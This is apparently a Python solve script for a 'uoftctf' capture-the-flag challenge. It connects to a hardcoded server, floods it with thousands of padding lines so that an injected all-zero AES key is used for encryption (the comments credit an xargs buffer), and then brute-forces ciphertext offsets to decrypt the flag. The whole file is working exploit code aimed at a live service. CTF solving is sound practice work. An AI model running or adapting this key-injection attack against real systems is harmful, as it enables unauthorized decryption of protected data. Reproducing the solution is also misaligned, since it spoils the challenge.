#!/usr/bin/env python3
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import socket
import sys

def try_offset(key_position):
    """Try placing fake key at specific position"""
    my_key_hex = "00000000000000000000000000000000"
    my_key = bytes.fromhex(my_key_hex)

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("34.86.4.154", 5000))
    s.settimeout(10)

    # Receive welcome
    data = b""
    while b"EOF" not in data:
        data += s.recv(1024)

    lines = []

    # First add an empty line to separate from random key
    lines.append("")

    # Send padding lines
    total_padding = 6000
    for i in range(key_position):
        lines.append("A" * 16)

    # Insert our controlled key
    lines.append(my_key_hex)

    # More padding after
    for i in range(total_padding - key_position):
        lines.append("B" * 16)

    lines.append("EOF")

    payload = "\n".join(lines) + "\n"
    s.sendall(payload.encode())

    # Receive all
    data = b""
    while True:
        try:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
        except:
            break
    s.close()

    output = data.decode()

    # Extract ciphertext
    for line in output.split("\n"):
        line = line.strip()
        if line and len(line) > 60 and all(c in '0123456789abcdef' for c in line):
            ct_hex = line
            break
    else:
        return None

    ct_bytes = bytes.fromhex(ct_hex)

    # Try to decrypt with our key at various offsets
    for offset in range(0, len(ct_bytes) - 32, 16):
        iv = ct_bytes[offset:offset+16]

        for ct_len in range(16, min(256, len(ct_bytes) - offset - 16) + 1, 16):
            ct = ct_bytes[offset+16:offset+16+ct_len]

            try:
                cipher = AES.new(my_key, AES.MODE_CBC, iv)
                pt = unpad(cipher.decrypt(ct), AES.block_size)

                if b"uoftctf{" in pt.lower() or b"uotctf{" in pt.lower():
                    return pt.decode()

                # Also check for flag-like content
                if b"{" in pt and b"}" in pt and len(pt) < 100:
                    try:
                        decoded = pt.decode()
                        if "ctf" in decoded.lower():
                            return decoded
                    except:
                        pass
            except:
                pass

    return None

# Try placing key at the very end - right before flag
print("[*] Trying with key at very end of padding...")

my_key_hex = "00000000000000000000000000000000"
my_key = bytes.fromhex(my_key_hex)

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("34.86.4.154", 5000))
s.settimeout(15)

# Receive welcome
data = b""
while b"EOF" not in data:
    data += s.recv(1024)
print("[*] Connected")

lines = []
lines.append("")  # Empty line to separate from real key

# Large amount of padding to fill xargs buffer multiple times
for i in range(10000):
    lines.append("X" * 16)

# Put our fake key at the very end - hopefully right before flag
lines.append(my_key_hex)

lines.append("EOF")

payload = "\n".join(lines) + "\n"
s.sendall(payload.encode())
print(f"[*] Sent {len(lines)} lines")

# Receive all
data = b""
while True:
    try:
        chunk = s.recv(8192)
        if not chunk:
            break
        data += chunk
    except:
        break
s.close()

output = data.decode()
print(f"[*] Received {len(output)} bytes")

# Extract ciphertext
ct_hex = None
for line in output.split("\n"):
    line = line.strip()
    if line and len(line) > 60 and all(c in '0123456789abcdef' for c in line):
        ct_hex = line
        break

if not ct_hex:
    print("[-] No ciphertext found")
    print(output[-500:])
    sys.exit(1)

print(f"[*] Ciphertext: {len(ct_hex)} hex chars")

ct_bytes = bytes.fromhex(ct_hex)

# Try decrypting from the END of the ciphertext
# The flag should be in the last invocation
print("[*] Scanning for flag in decrypted data...")

for offset in range(0, len(ct_bytes) - 32, 16):
    iv = ct_bytes[offset:offset+16]

    for ct_len in range(16, min(512, len(ct_bytes) - offset - 16) + 1, 16):
        ct = ct_bytes[offset+16:offset+16+ct_len]

        try:
            cipher = AES.new(my_key, AES.MODE_CBC, iv)
            pt = unpad(cipher.decrypt(ct), AES.block_size)

            pt_lower = pt.lower()
            if b"uoftctf" in pt_lower or b"flag" in pt_lower:
                print(f"\n[+] FOUND at offset {offset}:")
                print(pt)
                print()

            # Check for valid flag format
            if b"ctf{" in pt_lower:
                print(f"[+] Possible flag at offset {offset}: {pt}")
        except:
            pass
